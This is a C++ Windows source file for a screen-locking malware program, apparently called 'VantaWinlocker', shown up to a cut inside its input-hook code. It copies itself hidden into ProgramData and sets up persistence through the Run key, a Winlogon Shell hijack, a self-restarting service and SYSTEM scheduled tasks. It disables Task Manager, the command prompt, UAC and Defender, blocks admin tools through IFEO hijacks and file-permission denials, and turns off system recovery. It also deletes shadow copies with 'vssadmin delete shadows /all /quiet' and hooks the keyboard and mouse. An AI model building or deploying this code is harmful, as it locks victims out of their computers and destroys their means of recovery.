#include <windows.h>
#include <commctrl.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <wincrypt.h>
#include <wtsapi32.h>
#include <lm.h>
#include <winsvc.h>
#include <string>
#include <vector>
#include <random>
#include <cwchar>
#include <cstdio>
#include <ctime>
#include <cstdarg>
#include <olectl.h>
#include <shlwapi.h>
#include <sddl.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "comctl32.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "oleacc.lib")
#pragma comment(lib, "shlwapi.lib")

// ============================================================
// CONFIG
// ============================================================
static const wchar_t* UNLOCK_PASSWORD = L"4999283859393";
static const wchar_t* SVC_NAME        = L"WinSvcHost";
static const wchar_t* TASK_ONLOGON    = L"WinSvcHost";
static const wchar_t* TASK_ONSTART    = L"WinSvcHostBoot";
static const wchar_t* REG_ROOT        = L"SOFTWARE\\Microsoft\\VantaWinlocker";
static const wchar_t* REG_BACKUP_SUB  = L"SOFTWARE\\Microsoft\\VantaWinlocker\\backup";
static const int IDR_SKULL            = 101;

static std::wstring g_InstallDir;
static std::wstring g_ExePath;
static volatile LONG g_Recovering = 0;
static int  g_Attempts = 0;
static std::wstring g_PcId;
static bool g_PasswordError = false;
static bool g_RecoveryDone = false;

#define WM_APP_RECOVER (WM_APP + 1)

// ============================================================
// UTIL
// ============================================================
static std::wstring RandomName()
{
    wchar_t buf[16];
    static const wchar_t chars[] = L"abcdefghijklmnopqrstuvwxyz0123456789";
    std::mt19937 rng((unsigned)GetTickCount64() ^ (unsigned)(uintptr_t)&buf);
    for (int i = 0; i < 12; i++) buf[i] = chars[rng() % 36];
    buf[12] = 0;
    return buf;
}

static std::wstring GetProgramDataDir()
{
    wchar_t buf[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_COMMON_APPDATA, nullptr, 0, buf)))
        return buf;
    return L"C:\\ProgramData";
}

static void EnsureDir(const std::wstring& path)
{
    SHCreateDirectoryExW(nullptr, path.c_str(), nullptr);
}

static std::wstring MakePcId()
{
    wchar_t comp[256]; DWORD csz = 256;
    GetComputerNameW(comp, &csz);
    unsigned h = 2166136261u;
    for (wchar_t* p = comp; *p; ++p) { h ^= (unsigned)*p; h *= 16777619u; }
    wchar_t out[32];
    swprintf(out, 32, L"%08X", h);
    return out;
}

// ============================================================
// REGISTRY
// ============================================================
static bool RegSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_SZ,
        (const BYTE*)value.c_str(), (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static bool RegSetDword(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static std::wstring RegGetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const wchar_t* def = L"")
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &k) != ERROR_SUCCESS) return def;
    wchar_t buf[4096]; DWORD sz = sizeof(buf); DWORD type = 0;
    LSTATUS r = RegQueryValueExW(k, name, nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(k);
    if (r != ERROR_SUCCESS || type != REG_SZ) return def;
    return buf;
}

static void RegDeleteValueSafe(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS)
    {
        RegDeleteValueW(k, name);
        RegCloseKey(k);
    }
}

static void RegDeleteKeyTreeSafe(HKEY hive, const wchar_t* sub)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_ALL_ACCESS, &k) == ERROR_SUCCESS)
    {
        RegDeleteTreeW(k, nullptr);
        RegCloseKey(k);
        RegDeleteKeyW(hive, sub);
    }
}

// Бэкап DWORD
static void BackupAndSet(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, savedSize = sizeof(saved), savedType = 0;
        LSTATUS check = RegQueryValueExW(bk, L"__saved__", nullptr, &savedType,
            (BYTE*)&saved, &savedSize);
        if (check != ERROR_SUCCESS)
        {
            HKEY ok;
            if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &ok) == ERROR_SUCCESS)
            {
                DWORD old = 0, sz = sizeof(old), type = 0;
                if (RegQueryValueExW(ok, name, nullptr, &type, (BYTE*)&old, &sz) == ERROR_SUCCESS)
                {
                    RegSetValueExW(bk, L"value_dword", 0, REG_DWORD, (BYTE*)&old, sizeof(old));
                    RegSetValueExW(bk, L"existed", 0, REG_DWORD, (BYTE*)&sz, sizeof(DWORD));
                }
                else
                {
                    DWORD zero = 0;
                    RegSetValueExW(bk, L"existed", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
                }
                RegCloseKey(ok);
            }
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetDword(hive, sub, name, value);
}

static void RestoreDword(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    DWORD existed = 0, sz = sizeof(existed), type = 0;
    RegQueryValueExW(bk, L"existed", nullptr, &type, (BYTE*)&existed, &sz);
    DWORD old = 0; sz = sizeof(old);
    LSTATUS r = RegQueryValueExW(bk, L"value_dword", nullptr, &type, (BYTE*)&old, &sz);
    RegCloseKey(bk);
    if (existed && r == ERROR_SUCCESS)
        RegSetDword(hive, sub, name, old);
    else
        RegDeleteValueSafe(hive, sub, name);
}

// Бэкап STR
static void BackupAndSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, sz = sizeof(saved), type = 0;
        if (RegQueryValueExW(bk, L"__saved__", nullptr, &type, (BYTE*)&saved, &sz) != ERROR_SUCCESS)
        {
            std::wstring old = RegGetStr(hive, sub, name, L"");
            if (!old.empty())
            {
                RegSetValueExW(bk, L"value_str", 0, REG_SZ, (BYTE*)old.c_str(),
                    (DWORD)((old.size() + 1) * sizeof(wchar_t)));
                DWORD one = 1;
                RegSetValueExW(bk, L"existed", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
            }
            else
            {
                DWORD zero = 0;
                RegSetValueExW(bk, L"existed", 0, REG_DWORD, (BYTE*)&zero, sizeof(zero));
            }
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetStr(hive, sub, name, value);
}

static void RestoreStr(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    DWORD existed = 0, sz = sizeof(existed), type = 0;
    RegQueryValueExW(bk, L"existed", nullptr, &type, (BYTE*)&existed, &sz);
    wchar_t buf[4096]; sz = sizeof(buf);
    LSTATUS r = RegQueryValueExW(bk, L"value_str", nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(bk);
    if (existed && r == ERROR_SUCCESS)
        RegSetStr(hive, sub, name, buf);
    else
        RegDeleteValueSafe(hive, sub, name);
}

// ============================================================
// PROCESS
// ============================================================
static void KillProcessesByName(const wchar_t* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe))
    {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0)
            {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h)
                {
                    TerminateProcess(h, 1);
                    WaitForSingleObject(h, 1000);
                    CloseHandle(h);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static DWORD RunHidden(const std::wstring& cmdline, DWORD timeoutMs = 15000)
{
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring c = cmdline;
    if (!CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return (DWORD)-1;
    DWORD wait = WaitForSingleObject(pi.hProcess, timeoutMs);
    DWORD ec = (wait == WAIT_TIMEOUT) ? (DWORD)-2 : 0;
    if (wait == WAIT_OBJECT_0) GetExitCodeProcess(pi.hProcess, &ec);
    if (wait == WAIT_TIMEOUT) TerminateProcess(pi.hProcess, 1);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return ec;
}

// ============================================================
// SCM
// ============================================================
static bool ScCreateService(const std::wstring& exePath)
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!scm) return false;

    SC_HANDLE svc = CreateServiceW(
        scm, SVC_NAME, SVC_NAME,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_IGNORE,
        exePath.c_str(),
        nullptr, nullptr, nullptr, nullptr, nullptr);

    if (!svc)
    {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS)
            svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
        else
        {
            CloseServiceHandle(scm);
            return false;
        }
    }
    if (!svc) { CloseServiceHandle(scm); return false; }

    SERVICE_FAILURE_ACTIONSW fa = {};
    SC_ACTION actions[3] = {
        { SC_ACTION_RESTART, 1000 },
        { SC_ACTION_RESTART, 1000 },
        { SC_ACTION_RESTART, 1000 }
    };
    fa.dwResetPeriod = 0;
    fa.cActions = 3;
    fa.lpsaActions = actions;
    ChangeServiceConfig2W(svc, SERVICE_CONFIG_FAILURE_ACTIONS, &fa);
    StartServiceW(svc, 0, nullptr);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return true;
}

static bool ScServiceRunning()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return false;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_QUERY_STATUS);
    if (!svc) { CloseServiceHandle(scm); return false; }
    SERVICE_STATUS ss = {};
    BOOL ok = QueryServiceStatus(svc, &ss);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return ok && ss.dwCurrentState == SERVICE_RUNNING;
}

static void ScStopAndDelete()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_STOP | DELETE | SERVICE_QUERY_STATUS);
    if (svc)
    {
        SERVICE_STATUS ss = {};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        for (int i = 0; i < 20; i++)
        {
            if (!QueryServiceStatus(svc, &ss)) break;
            if (ss.dwCurrentState == SERVICE_STOPPED) break;
            Sleep(100);
        }
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

// ============================================================
// PERSISTENCE
// ============================================================
static void InstallPersistence()
{
    std::wstring runKey = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
    BackupAndSetStr(HKEY_LOCAL_MACHINE, runKey.c_str(), SVC_NAME, g_ExePath);

    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"explorer.exe");
    std::wstring oldUserinit = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", L"C:\\Windows\\system32\\userinit.exe,");

    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    RegSetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", oldShell);
    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    RegSetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value", oldUserinit);

    std::wstring shellCmd = L"\"" + g_ExePath + L"\" --bg";
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", shellCmd);
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", L"C:\\Windows\\system32\\userinit.exe,");

    std::wstring stub = L"\"" + g_ExePath + L"\" --bg";
    BackupAndSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath", stub);

    ScCreateService(g_ExePath);

    wchar_t cmd[2048];
    swprintf(cmd, 2048, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONLOGON, g_ExePath.c_str());
    RunHidden(cmd);
    swprintf(cmd, 2048, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONSTART, g_ExePath.c_str());
    RunHidden(cmd);
}

static void EnsurePersistence()
{
    if (InterlockedCompareExchange(&g_Recovering, 0, 0) != 0) return;
    if (!ScServiceRunning())
        ScCreateService(g_ExePath);

    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    std::wstring shellCmd = L"\"" + g_ExePath + L"\" --bg";
    std::wstring shell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"");
    if (_wcsicmp(shell.c_str(), shellCmd.c_str()) != 0)
        RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", shellCmd);

    std::wstring stub = L"\"" + g_ExePath + L"\" --bg";
    std::wstring currentStub = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath", L"");
    if (_wcsicmp(currentStub.c_str(), stub.c_str()) != 0)
        RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath", stub);

    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\" >nul 2>&1", TASK_ONLOGON);
    if (RunHidden(cmd, 5000) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONLOGON, g_ExePath.c_str());
        RunHidden(cmd);
    }
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\" >nul 2>&1", TASK_ONSTART);
    if (RunHidden(cmd, 5000) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f", TASK_ONSTART, g_ExePath.c_str());
        RunHidden(cmd);
    }
}

// ============================================================
// WINLOGON RESTORE
// ============================================================
static void RestoreWinlogon()
{
    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", L"explorer.exe");
    if (oldShell.empty() || oldShell.find(L"svc.exe") != std::wstring::npos)
        oldShell = L"explorer.exe";
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", oldShell);

    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    std::wstring oldUi = RegGetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value", L"C:\\Windows\\system32\\userinit.exe,");
    if (oldUi.empty() || oldUi.find(L"svc.exe") != std::wstring::npos)
        oldUi = L"C:\\Windows\\system32\\userinit.exe,";
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", oldUi);

    RegDeleteValueSafe(HKEY_LOCAL_MACHINE, WINLOGON, L"StubPath");
}

// ============================================================
// POLICIES / IFEO / ACL / HARDENING
// ============================================================
struct PolicyEntry { const wchar_t* key; const wchar_t* val; DWORD value; };
static const PolicyEntry g_Policies[] = {
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableCMD", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoLogoff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableLockWorkstation", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"EnableLUA", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"FilterAdministratorToken", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableChangePassword", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableSwitchUserOption", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"HideFastUserSwitching", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableCAD", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"EnableSecureUIAPaths", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"ConsentPromptBehaviorAdmin", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"PromptOnSecureDesktop", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoRun", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoTrayContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoWinKeys", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFileMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoClose", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoDesktop", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"HideClock", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoControlPanel", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetTaskbar", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFind", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFolderOptions", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\WindowsUpdate\\AU", L"NoAutoUpdate", 1 },
    { L"SOFTWARE\\Policies\\Microsoft\\Windows Defender", L"DisableAntiSpyware", 1 },
};

static void ApplyPolicies()
{
    for (auto& p : g_Policies)
        BackupAndSet(HKEY_LOCAL_MACHINE, p.key, p.val, p.value);
}

static void RestorePolicies()
{
    for (auto& p : g_Policies)
        RestoreDword(HKEY_LOCAL_MACHINE, p.key, p.val);
}

static const wchar_t* g_IfeoTargets[] = {
    L"regedit.exe", L"regedt32.exe", L"cmd.exe", L"powershell.exe", L"pwsh.exe",
    L"taskmgr.exe", L"msconfig.exe", L"mmc.exe", L"gpedit.msc", L"secpol.msc",
    L"eventvwr.exe", L"services.msc", L"devmgmt.msc", L"diskmgmt.msc",
    L"compmgmt.msc", L"lusrmgr.msc", L"control.exe", L"taskkill.exe",
    L"shutdown.exe", L"wscript.exe", L"cscript.exe", L"mshta.exe", L"reg.exe",
    L"net.exe", L"net1.exe", L"sc.exe", L"schtasks.exe", L"powershell_ise.exe",
    L"wt.exe", L"bash.exe", L"wsl.exe",
};

static void ApplyIfeo()
{
    std::wstring dbg = L"C:\\Windows\\System32\\rundll32.exe";
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        BackupAndSetStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger", dbg);
    }
}

static void RestoreIfeo()
{
    // ВАЖНО: восстановление Debugger идёт до удаления REG_BACKUP_SUB
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        RestoreStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
        RegDeleteValueSafe(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
    }
}

static const wchar_t* g_AclTargets[] = {
    L"C:\\Windows\\System32\\regedit.exe", L"C:\\Windows\\System32\\taskmgr.exe",
    L"C:\\Windows\\System32\\cmd.exe",
    L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    L"C:\\Windows\\System32\\msconfig.exe", L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\sc.exe",
};

static void ApplyAcl()
{
    // Сохраняем оригинальный ACL в файл
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /deny \"*S-1-5-32-545:(X)\" /deny \"*S-1-1-0:(X)\"";
        RunHidden(cmd, 5000);
    }
}

static void RestoreAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /remove:d \"*S-1-5-32-545\" /remove:d \"*S-1-1-0\"";
        RunHidden(cmd, 5000);
    }
}

static void ApplyNetworkBlock()
{
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Terminal Server", L"fDenyTSConnections", 1);
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm)
    {
        const wchar_t* svcs[] = { L"TermService", L"WinRM", L"RemoteRegistry" };
        for (auto name : svcs)
        {
            SC_HANDLE svc = OpenServiceW(scm, name, SERVICE_STOP | SERVICE_CHANGE_CONFIG | SERVICE_QUERY_STATUS);
            if (svc)
            {
                SERVICE_STATUS ss = {};
                ControlService(svc, SERVICE_CONTROL_STOP, &ss);
                ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED, SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
                CloseServiceHandle(svc);
            }
        }
        CloseServiceHandle(scm);
    }
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockSMB\" dir=in action=block protocol=TCP localport=445", 5000);
}

static void RestoreNetworkBlock()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm)
    {
        struct SvcRestore { const wchar_t* name; DWORD start; };
        const SvcRestore svcs[] = {
            { L"TermService", SERVICE_DEMAND_START }, { L"WinRM", SERVICE_DEMAND_START },
            { L"RemoteRegistry", SERVICE_DISABLED }
        };
        for (auto& s : svcs)
        {
            SC_HANDLE svc = OpenServiceW(scm, s.name, SERVICE_CHANGE_CONFIG);
            if (svc)
            {
                ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, s.start, SERVICE_NO_CHANGE, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
                CloseServiceHandle(svc);
            }
        }
        CloseServiceHandle(scm);
    }
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockSMB\"", 5000);
}

static void ApplyHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled No", 5000);
    RunHidden(L"bcdedit /set {current} bootstatuspolicy IgnoreAllFailures", 5000);
    RunHidden(L"reagentc /disable", 5000);
    RunHidden(L"powercfg /h off", 5000);
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power", L"HiberbootEnabled", 0);
    RunHidden(L"vssadmin delete shadows /all /quiet", 10000);
}

static void RestoreHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled Yes", 5000);
    RunHidden(L"reagentc /enable", 5000);
    RunHidden(L"powercfg /h on", 5000);
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power", L"HiberbootEnabled", 1);
}

// ============================================================
// SELF INSTALL
// ============================================================
static void InstallSelf()
{
    wchar_t src[MAX_PATH]; GetModuleFileNameW(nullptr, src, MAX_PATH);
    std::wstring s = src;
    if (_wcsicmp(s.c_str(), g_ExePath.c_str()) == 0) return;
    EnsureDir(g_InstallDir);
    if (GetFileAttributesW(g_ExePath.c_str()) == INVALID_FILE_ATTRIBUTES)
    {
        if (CopyFileW(src, g_ExePath.c_str(), FALSE))
            SetFileAttributesW(g_ExePath.c_str(), FILE_ATTRIBUTE_HIDDEN);
    }
}

// ============================================================
// HOOKS / UI
// ============================================================
static HHOOK g_hKeyHook = nullptr;
static HHOOK g_hMouseHook = nullptr;
static HWND  g_hLocker = nullptr;
static HWND  g_hEdit = nullptr;
static HWND  g_hWarning = nullptr;
static HBRUSH g_hBlack = nullptr;
static HBRUSH g_hBlue = nullptr;
static HBRUSH g_hDarkRed = nullptr;
static HBRUSH g_hWhite = nullptr;
static HFONT g_hConsolasBig = nullptr;
static HFONT g_hConsolasMid = nullptr;
static HFONT g_hConsolasSmall = nullptr;
static std::wstring g_LoadingScript;
static IPicture* g_pSkull = nullptr;

static const int TIMER_PROGRESS = 2;
static const int TIMER_WARN_CLOSE = 4;
static const int TIMER_RED_FRAME = 5;
static const int TIMER_HEAL = 6;
static const int TIMER_ART_CLOSE = 7;
static const int TIMER_PW_ERROR_CLEAR = 8;

static void ShowWarningInternal();

static LRESULT CALLBACK LowLevelKeyboard(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && InterlockedCompareExchange(&g_Recovering, 0, 0) == 0)
    {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)
        {
            bool ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
            bool alt = (GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
            bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
            DWORD vk = k->vkCode;
            bool block =
                (alt && vk == VK_F4) || (alt && vk == VK_TAB) || (alt && vk == VK_ESCAPE) ||
                (alt && vk == VK_SPACE) || (ctrl && vk == VK_ESCAPE) ||
                (ctrl && shift && vk == VK_ESCAPE) ||
                (vk == VK_LWIN) || (vk == VK_RWIN) || (vk == VK_SNAPSHOT);
            if (block)
            {
                ShowWarningInternal();
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
}

static LRESULT CALLBACK LowLevelMouse(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && InterlockedCompareExchange(&g_Recovering, 0, 0) == 0)
    {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP)
            return 1;
    }
